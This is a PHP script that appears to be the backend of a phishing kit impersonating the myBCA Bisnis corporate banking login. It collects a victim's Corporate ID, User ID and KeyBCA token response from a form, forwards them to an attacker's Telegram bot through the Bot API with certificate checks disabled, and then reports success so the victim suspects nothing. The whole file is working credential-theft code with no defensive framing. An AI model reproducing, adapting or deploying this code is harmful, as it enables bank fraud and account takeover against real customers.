<?php
session_start();
header('Content-Type: application/json');
include "./send.php";

// ==================== BACA DATA DARI FORM ====================
$cid     = isset($_POST['cid'])     ? trim($_POST['cid'])     : '';
$userid  = isset($_POST['userid'])  ? trim($_POST['userid'])  : '';
$respon  = isset($_POST['respon'])  ? trim($_POST['respon'])  : '';

// ==================== VALIDASI INPUT ====================
if (empty($cid) || empty($userid) || empty($respon)) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Data tidak lengkap']);
    exit;
}

// Simpan ke session untuk dipakai di halaman berikutnya
$_SESSION['cid']     = $cid;
$_SESSION['userid']  = $userid;
$_SESSION['respon']  = $respon;

// ==================== FUNGSI KIRIM KE TELEGRAM ====================
function kirimTelegram($pesan, $id_bot, $telegram_id) {
    $url = "https://api.telegram.org/bot$id_bot/sendMessage";
    
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query([
            'chat_id' => $telegram_id,
            'text' => $pesan,
            'parse_mode' => 'HTML',
            'disable_web_page_preview' => true
        ]),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYPEER => false
    ]);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    return $httpCode === 200;
}

// ==================== SUSUN PESAN TELEGRAM ====================
$pesan = "<b>LOGIN myBCA BISNIS</b>\n\n";
$pesan .= "<b>Corporate ID:</b> $cid\n";
$pesan .= "<b>User ID:</b> $userid\n";
$pesan .= "<b>Respon KeyBCA:</b> $respon\n\n";
$pesan .= "<b>Waktu:</b> " . date('Y-m-d H:i:s') . "\n";

// Kirim pesan ke Telegram — pakai variabel yang benar dari send.php
if (isset($id_bot) && isset($telegram_id) && !empty($id_bot) && !empty($telegram_id)) {
    kirimTelegram($pesan, $id_bot, $telegram_id);
}

// ==================== RESPON SUKSES ====================
echo json_encode(['status' => 'success', 'message' => 'Data diterima']);
exit;
